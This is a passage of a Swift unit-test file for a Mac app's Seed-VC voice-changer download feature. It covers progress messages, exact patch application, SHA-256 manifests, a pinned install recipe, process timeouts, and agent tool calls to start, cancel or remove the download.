        XCTAssertEqual(said, VoiceChangerDownloadRow(pill: "Downloading 42%", text: "Step 4 of 5 · Downloading its weights · 1.02 GB of 2.49 GB", fraction: 0.4267, actions: [.stop]))
        said = row(VoiceChangerDownloadStatus(phase: .running, folder: folder))
        XCTAssertEqual(said.text, "Starting")

        // Stopped, and failed.
        said = row(VoiceChangerDownloadStatus(phase: .stopped, fraction: 0.118, folder: folder))
        XCTAssertEqual(said, VoiceChangerDownloadRow(pill: "Download stopped", text: "The download was stopped at 11%. What has arrived is kept, and carrying on starts from there.", actions: [.carryOn, .remove]))
        said = row(VoiceChangerDownloadStatus(phase: .failed("The weights did not finish downloading."), step: .weights, fraction: 0.118, folder: folder))
        XCTAssertEqual(said, VoiceChangerDownloadRow(pill: "Download failed", text: "The download stopped at 11%. The weights did not finish downloading.", isProblem: true, actions: [.tryAgain, .remove]))
        said = row(VoiceChangerDownloadStatus(phase: .failed("x"), fraction: 0.5, folder: folder), chosen: "/Users/me/seed-vc", refusal: "No room.")
        XCTAssertNil(said.pill)
        XCTAssertEqual(said.actions, [.remove])

        // Here: in use, or beside a folder of the person's own.
        said = row(VoiceChangerDownloadStatus(phase: .done, fraction: 1, folder: folder, bytesOnDisk: 3_400_000_000), chosen: folder + "/")
        XCTAssertEqual(said, VoiceChangerDownloadRow(text: "Downloaded by Directors Chair: 3.4 GB on this Mac. Removing it gives that back; it can be downloaded again.", actions: [.remove]))
        said = row(VoiceChangerDownloadStatus(phase: .done, fraction: 1, folder: folder, bytesOnDisk: 3_400_000_000, remark: "The test take was skipped."), chosen: "/Users/me/seed-vc")
        XCTAssertEqual(said, VoiceChangerDownloadRow(text: "Directors Chair's own copy of Seed-VC is downloaded (3.4 GB), but another folder is in use. The test take was skipped.", actions: [.use, .remove]))
        said = row(VoiceChangerDownloadStatus(phase: .done, fraction: 1, folder: folder))
        XCTAssertTrue(said.text.contains("but no folder is chosen"))
        XCTAssertEqual([.carryOn, .tryAgain, .stop, .use, .remove].map { VoiceChangerDownload.title(of: $0) }, ["Carry On", "Try Again", "Stop", "Use It", "Remove"])
    }

    // MARK: - Corrections and checksums

    func testAPatchIsAppliedExactlyOrNotAtAll() throws {
        let folder = outside.appendingPathComponent("patching", isDirectory: true)
        try FileManager.default.createDirectory(at: folder.appendingPathComponent("modules"), withIntermediateDirectories: true)
        let text = (1...12).map { "line \($0)" }.joined(separator: "\n") + "\n"
        try text.write(to: folder.appendingPathComponent("a.py"), atomically: true, encoding: .utf8)
        try "one\n\ntwo\n".write(to: folder.appendingPathComponent("modules/b.py"), atomically: true, encoding: .utf8)
        let patch = outside.appendingPathComponent("two-files.patch")
        // Two hunks in one file (the second moved by the first), a second file, and a context line that lost its space.
        try """
        Words before the patch are passed over.
        --- a/a.py
        +++ b/a.py
        @@ -2,3 +2,4 @@
         line 2
        -line 3
        +line three
        +line three and a half
         line 4
        @@ -9,3 +10,2 @@ def somewhere():
         line 9
        -line 10
         line 11
        diff --git a/modules/b.py b/modules/b.py
        --- a/modules/b.py
        +++ b/modules/b.py
        @@ -1,3 +1,3 @@
         one

        -two
        +2

        """.write(to: patch, atomically: true, encoding: .utf8)
        XCTAssertEqual(try SeedVCPatch.apply(patch, in: folder), ["a.py", "modules/b.py"])
        XCTAssertEqual(try String(contentsOf: folder.appendingPathComponent("a.py"), encoding: .utf8),
                       "line 1\nline 2\nline three\nline three and a half\nline 4\nline 5\nline 6\nline 7\nline 8\nline 9\nline 11\nline 12\n")
        XCTAssertEqual(try String(contentsOf: folder.appendingPathComponent("modules/b.py"), encoding: .utf8), "one\n\n2\n")

        // Applied twice it no longer fits, and neither file is touched: the second file would still fit its own hunk.
        try "one\n\ntwo\n".write(to: folder.appendingPathComponent("modules/b.py"), atomically: true, encoding: .utf8)
        XCTAssertThrowsError(try SeedVCPatch.apply(patch, in: folder)) { error in
            XCTAssertEqual(error as? SeedVCPatchError, .doesNotApply(file: "a.py"))
        }
        XCTAssertEqual(try String(contentsOf: folder.appendingPathComponent("modules/b.py"), encoding: .utf8), "one\n\ntwo\n")

        // Lines that have moved are found when they occur once, and refused when they occur twice.
        let moved = SeedVCPatch.Hunk(start: 40, old: ["b", "c"], new: ["b", "C"])
        XCTAssertEqual(try SeedVCPatch.apply([moved], to: "a\nb\nc\nd", file: "x"), "a\nb\nC\nd")
        XCTAssertThrowsError(try SeedVCPatch.apply([moved], to: "b\nc\nb\nc", file: "x"))

        // A patch that reaches outside its folder, or is not a patch, is refused.
        let outsider = outside.appendingPathComponent("outside.patch")
        try "--- a/../elsewhere.py\n+++ b/../elsewhere.py\n@@ -1 +1 @@\n-a\n+b\n".write(to: outsider, atomically: true, encoding: .utf8)
        XCTAssertThrowsError(try SeedVCPatch.apply(outsider, in: folder)) { error in
            XCTAssertEqual(error as? SeedVCPatchError, .unreadable("outside.patch"))
        }
        let nothing = outside.appendingPathComponent("nothing.patch")
        try "just words\n".write(to: nothing, atomically: true, encoding: .utf8)
        XCTAssertThrowsError(try SeedVCPatch.apply(nothing, in: folder))
        XCTAssertEqual(SeedVCPatchError.doesNotApply(file: "inference.py").errorDescription, "A correction for this Mac no longer fits inference.py.")
    }

    func testChecksumsAreSHA256AndAListNamesWhatDiffers() throws {
        XCTAssertEqual(SeedVCChecksum.sha256(of: Data("abc".utf8)), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        let folder = outside.appendingPathComponent("listed", isDirectory: true)
        try FileManager.default.createDirectory(at: folder.appendingPathComponent("deep"), withIntermediateDirectories: true)
        // Larger than one piece of reading.
        let big = Data(repeating: 7, count: 9 * 1024 * 1024 + 3)
        try big.write(to: folder.appendingPathComponent("big.bin"))
        XCTAssertEqual(try SeedVCChecksum.sha256(of: folder.appendingPathComponent("big.bin")), SeedVCChecksum.sha256(of: big))
        try "abc".write(to: folder.appendingPathComponent("deep/a.txt"), atomically: true, encoding: .utf8)
        let manifest = SeedVCChecksum.manifest("""
        # a note
        ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad  deep/a.txt
        ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad  big.bin
        ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad  not there.txt
        not a line
        """)
        XCTAssertEqual(manifest.map(\.path), ["deep/a.txt", "big.bin", "not there.txt"])
        XCTAssertEqual(SeedVCChecksum.differing(from: manifest, in: folder), ["big.bin", "not there.txt"])
        XCTAssertEqual(SeedVCChecksum.unlisted(in: folder, by: manifest), [])
        try "x".write(to: folder.appendingPathComponent("deep/.b.txt"), atomically: true, encoding: .utf8)
        XCTAssertEqual(SeedVCChecksum.unlisted(in: folder, by: manifest), ["deep/.b.txt"])
    }

    /// What ships in the app is what was verified against the real install on 30 Dec 2026.
    func testTheShippedRecipeAndItsFilesAgree() throws {
        let recipe = SeedVCRecipe.shipped
        let files = try XCTUnwrap(SeedVCSetupFiles.shipped, "the Setup folder is in the package's resources")

        XCTAssertEqual(recipe.commit, "51383efd921027683c89e5348211d93ff12ac2a8")
        XCTAssertEqual(recipe.sourceArchive.absoluteString, "https://github.com/Plachtaa/seed-vc/archive/51383efd921027683c89e5348211d93ff12ac2a8.tar.gz")
        XCTAssertEqual(recipe.uvArchive.absoluteString, "https://github.com/astral-sh/uv/releases/download/0.13.13/uv-aarch64-apple-darwin.tar.gz")
        XCTAssertEqual(recipe.uvSHA256.count, 64)
        for address in [recipe.sourceArchive, recipe.uvArchive] { XCTAssertEqual(address.scheme, "https") }

        // The list covers the whole program, the two files that are corrected among them.
        let manifest = SeedVCChecksum.manifest(try String(contentsOf: files.manifest, encoding: .utf8))
        XCTAssertEqual(manifest.count, 112)
        XCTAssertEqual(Set(manifest.map(\.path)).count, 112)
        for name in ["inference.py", "hf_utils.py", "modules/bigvgan/bigvgan.py", "modules/rmvpe.py", "LICENSE"] {
            XCTAssertTrue(manifest.contains { $0.path == name }, name)
        }

        // Each correction is a patch for the file the recipe names, and changes that file's checksum.
        XCTAssertEqual(recipe.corrections.map(\.file), ["inference.py", "modules/bigvgan/bigvgan.py"])
        for correction in recipe.corrections {
            let text = try String(contentsOf: files.corrections.appendingPathComponent(correction.patch), encoding: .utf8)
            let changes = try SeedVCPatch.parse(text, named: correction.patch)
            XCTAssertEqual(changes.map(\.file), [correction.file])
            XCTAssertEqual(changes[0].hunks.count, 1)
            XCTAssertTrue(text.contains("GNU General Public License"), "a change to a GPL program carries its licence")
            XCTAssertNotEqual(manifest.first { $0.path == correction.file }?.sha256, correction.sha256After)
        }

        // The packages are pinned, with checksums, at the versions Seed-VC was run with.
        let packages = try String(contentsOf: files.requirements, encoding: .utf8)
        for pin in ["torch==2.6.0", "torchaudio==2.6.0", "transformers==4.46.3", "numpy==1.26.4", "librosa==0.10.2", "descript-audio-codec==1.0.0", "huggingface-hub==0.36.2"] {
            XCTAssertTrue(packages.contains("\n\(pin) \\\n    --hash=sha256:"), pin)
        }
        let pinned = packages.components(separatedBy: "\n").filter { $0.contains("==") && !$0.hasPrefix("#") && !$0.hasPrefix(" ") }
        XCTAssertEqual(pinned.count, 100)
        XCTAssertFalse(packages.contains("/Users/"), "nothing of the Mac it was made on")
        XCTAssertEqual(recipe.torch, "2.6.0")

        // The weights are the five the folder check asks for and the four small files beside them.
        XCTAssertEqual(recipe.weights.count, 9)
        XCTAssertEqual(recipe.weightBytes, 2_486_313_240)
        for needed in VoiceChangerInstall.weights {
            XCTAssertTrue(recipe.weights.contains { $0.file == needed.file && $0.folder == needed.folder }, needed.file)
        }
        let script = try String(contentsOf: files.fetchScript, encoding: .utf8)
        for weight in recipe.weights {
            XCTAssertEqual(weight.sha256.count, 64)
            XCTAssertTrue(script.contains("(\"\(weight.repository)\", \"\(weight.file)\""), "the fetch names \(weight.file)")
        }
        XCTAssertTrue(script.contains("GNU General Public License"))

        // What a person is told it costs.
        XCTAssertEqual(recipe.downloadBytes, recipe.uvBytes + recipe.sourceBytes + recipe.environmentDownloadBytes + recipe.weightBytes)
        XCTAssertGreaterThan(recipe.peakBytes, recipe.diskBytes)
        XCTAssertEqual(VoiceChangerDownload.defaultRoot.path.hasSuffix("Application Support/DirectorsChair/VoiceChanger"), true)
    }

    // MARK: - The real program runner

    func testAProgramIsRunToItsEndAndStoppedWhenAskedOrLate() async throws {
        let runner = VoiceChangerProcessRunner()
        let said = LineBox()
        let shell = URL(fileURLWithPath: "/bin/sh")
        let result = try await runner.run(VoiceChangerCommand(executable: shell, arguments: ["-c", "echo one; echo $WORD; echo oops >&2; exit 3"],
                                                              folder: outside, environment: ["WORD": "two", "PATH": "/usr/bin:/bin"], limit: 30)) { said.add($0) }
        XCTAssertEqual(result.status, 3)
        XCTAssertEqual(said.lines, ["one", "two"])
        XCTAssertEqual(result.said, "oops")

        // Stopping the task stops the program.
        let began = Date()
        let long = Task {
            try await runner.run(VoiceChangerCommand(executable: shell, arguments: ["-c", "sleep 30"], folder: outside, environment: [:], limit: 60)) { _ in }
        }
        try await Task.sleep(nanoseconds: 300_000_000)
        long.cancel()
        do {
            _ = try await long.value
            XCTFail("should have been stopped")
        } catch {
            XCTAssertTrue(error is CancellationError, "\(error)")
        }
        XCTAssertLessThan(Date().timeIntervalSince(began), 10)

        // A program that runs past its time is stopped, and that is said.
        do {
            _ = try await runner.run(VoiceChangerCommand(executable: shell, arguments: ["-c", "sleep 30"], folder: outside, environment: [:], limit: 1)) { _ in }
            XCTFail("should have run out of time")
        } catch let error as VoiceChangerDownloadError {
            XCTAssertEqual(error, .failed("sh did not finish within 1 seconds and was stopped."))
        }

        // The app's quit stops whatever is running, without waiting for anyone.
        let quitting = Date()
        let left = Task {
            try await runner.run(VoiceChangerCommand(executable: shell, arguments: ["-c", "sleep 30"], folder: outside, environment: [:], limit: 60)) { _ in }
        }
        try await Task.sleep(nanoseconds: 300_000_000)
        VoiceChangerProcessRunner.stopAtQuit()
        let ended = try await left.value
        XCTAssertNotEqual(ended.status, 0)
        XCTAssertLessThan(Date().timeIntervalSince(quitting), 10)

        // A program that is not there.
        do {
            _ = try await runner.run(VoiceChangerCommand(executable: outside.appendingPathComponent("nothing"), arguments: [], folder: outside, environment: [:], limit: 5)) { _ in }
            XCTFail("should not have started")
        } catch let error as VoiceChangerDownloadError {
            XCTAssertTrue(error.errorDescription?.hasPrefix("nothing could not be started: ") ?? false, "\(error)")
        }
    }

    // MARK: - The tool

    func testAnAgentDownloadsStopsAndRemovesTheVoiceChanger() async throws {
        VoiceChanger.shared = SeedVCWorker(install: { VoiceChangerInstall.chosen() })
        let download = download()
        VoiceChangerDownload.shared = download
        let host = EditorToolHost(session: EditSession(projectFolder: outside))

        var state = try await call(host, "sound_voice_changer", .object([:]))
        XCTAssertEqual(state["setUp"]?.boolValue, false)
        XCTAssertEqual(state["download"]?["state"]?.stringValue, "none")
        XCTAssertEqual(state["download"]?["percent"]?.intValue, 0)
        XCTAssertEqual(state["download"]?["inUse"]?.boolValue, false)
        XCTAssertEqual(state["download"]?["folder"]?.stringValue, root.appendingPathComponent("seed-vc").path)
        XCTAssertTrue(state["note"]?.stringValue?.contains("Download it with sound_voice_changer_download, or name a Seed-VC folder that is already on this Mac with sound_voice_changer_set.") ?? false)

        await refused(host, "sound_voice_changer_download", ["action": "sideways"], saying: "action is start, cancel or remove")
        await refused(host, "sound_voice_changer_download", ["action": "cancel"], saying: "no download is running, so there is nothing to stop")

        // Started, it answers at once and goes on; its progress is read from the changer.
        runner.hold()
        state = try await call(host, "sound_voice_changer_download", .object([:]))
        XCTAssertTrue(state["said"]?.stringValue?.hasPrefix("The download has started and goes on in the app.") ?? false)
        for _ in 0..<400 where state["download"]?["step"]?.stringValue != "environment" {
            try await Task.sleep(nanoseconds: 10_000_000)
            state = try await call(host, "sound_voice_changer", .object([:]))
        }
        XCTAssertEqual(state["download"]?["state"]?.stringValue, "running")
        XCTAssertEqual(state["download"]?["step"]?.stringValue, "environment")
        XCTAssertEqual(state["download"]?["stepNumber"]?.intValue, 3)
        XCTAssertEqual(state["download"]?["steps"]?.intValue, 5)
        XCTAssertTrue(state["note"]?.stringValue?.contains("It is being downloaded") ?? false)
        state = try await call(host, "sound_voice_changer_download", ["action": "start"])
        XCTAssertEqual(state["said"]?.stringValue, "A download is already running. Read sound_voice_changer for how far it is.")
        await refused(host, "sound_voice_changer_download", ["action": "remove"], saying: "Stop the download before removing it")

        state = try await call(host, "sound_voice_changer_download", ["action": "cancel"])
        XCTAssertEqual(state["said"]?.stringValue, "The download was stopped. What is finished is kept, and start carries on from there.")
        XCTAssertEqual(state["download"]?["state"]?.stringValue, "stopped")
        XCTAssertEqual(state["setUp"]?.boolValue, false)

        // Carried on to its end, the changer is set up from the downloaded folder.
        runner.release()
        _ = try await call(host, "sound_voice_changer_download", .object([:]))
        await download.wait()
        state = try await call(host, "sound_voice_changer", .object([:]))
        XCTAssertEqual(state["download"]?["state"]?.stringValue, "done")
        XCTAssertEqual(state["download"]?["percent"]?.intValue, 100)
        XCTAssertEqual(state["download"]?["inUse"]?.boolValue, true)
        XCTAssertEqual(state["setUp"]?.boolValue, true)
        XCTAssertEqual(state["state"]?.stringValue, "ready")
        XCTAssertEqual(state["folder"]?.stringValue, root.appendingPathComponent("seed-vc").path)
        state = try await call(host, "sound_voice_changer_download", .object([:]))
        XCTAssertEqual(state["said"]?.stringValue, "Seed-VC is already downloaded. Nothing was fetched.")

        state = try await call(host, "sound_voice_changer_download", ["action": "remove"])
        XCTAssertEqual(state["said"]?.stringValue, "Everything the download had put on this Mac was removed. A Seed-VC folder chosen elsewhere is untouched.")
        XCTAssertEqual(state["download"]?["state"]?.stringValue, "none")
        XCTAssertEqual(state["setUp"]?.boolValue, false)
        XCTAssertFalse(FileManager.default.fileExists(atPath: root.path))
        state = try await call(host, "sound_voice_changer_download", ["action": "remove"])
        XCTAssertEqual(state["said"]?.stringValue, "Nothing of the download was on this Mac, so nothing was removed.")

        // A refusal is passed on with its reason, and a failure is read with its reason.
        VoiceChangerDownload.shared = self.download(free: 400_000_000)
        await refused(host, "sound_voice_changer_download", .object([:]), saying: "sound_voice_changer_download: There is not enough free space for the voice changer: it needs 1 GB free and this Mac has 400 MB. Nothing was downloaded.")
        let failing = self.download()
        VoiceChangerDownload.shared = failing
        fetcher.give(recipe.uvArchive, Data("something else".utf8))
        _ = try await call(host, "sound_voice_changer_download", .object([:]))
        await failing.wait()
        state = try await call(host, "sound_voice_changer", .object([:]))
        XCTAssertEqual(state["download"]?["state"]?.stringValue, "failed")
        XCTAssertEqual(state["download"]?["step"]?.stringValue, "installer")
        XCTAssertTrue(state["download"]?["error"]?.stringValue?.contains("its checksum differs") ?? false)
    }

    func testTheToolsAndTheGuideNameTheDownload() {
        XCTAssertTrue(SoundTools.ids.contains("sound_voice_changer_download"))
        let spec = SoundTools.specs.first { $0.id == "sound_voice_changer_download" }
        XCTAssertEqual(spec?.readOnly, false)
        XCTAssertEqual(spec?.params.map(\.name), ["action"])
        XCTAssertEqual(spec?.params.first?.options ?? [], ["start", "cancel", "remove"])
        XCTAssertTrue(spec?.summary.contains("GPL-3.0") ?? false)
        XCTAssertTrue(EditorGuide.full.contains("sound_voice_changer_download"))
        XCTAssertLessThan(EditorGuide.instructions.count, 4096)
        XCTAssertFalse(EditorGuide.full.contains("the app does not install it"))
        XCTAssertEqual(VoiceChangerDownloadStep.allCases.map(\.number), [1, 2, 3, 4, 5])
    }
}
